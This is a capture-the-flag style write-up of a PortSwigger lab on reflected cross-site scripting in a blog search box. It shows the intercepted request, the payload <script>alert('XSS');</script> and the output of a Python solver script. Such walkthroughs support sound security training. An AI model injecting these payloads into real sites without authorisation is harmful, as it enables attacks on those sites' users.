# Lab: Reflected XSS into HTML context with nothing encoded

### Instructions

This lab contains a simple reflected cross-site scripting vulnerability in the search functionality.

To solve the lab, perform a cross-site scripting attack that calls the alert function. 

### Solution

This lab has a search feature for the blog where users can search for posts by keyword.

We can intercept this in Burp to see what the request looks like:

```
GET /?search=test HTTP/1.1
Host: 0afe003303c8c23f804f12e4001600e5.web-security-academy.net
Cookie: session=yvz1oJxPGkcIi9zYkkbP8koC2yuzkMhO
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://0afe003303c8c23f804f12e4001600e5.web-security-academy.net/
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
Connection: keep-alive
```

Testing this for XSS we find we can throw an alert by searching:

```html
<script>alert('XSS');</script>	
```

This pops an alert box, which solves the lab.

### Python Solution

See `xss_01.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_01_reflected_xss_into_html_context_with_nothing_encoded]
└─$ python xss_01.py https://0a8600e00467b6bb800eee49006700cc.web-security-academy.net/
[*] Performing XSS to trigger an alert
[+] Payload is: <script>alert('XSS');</script>
[+] Lab solved!
```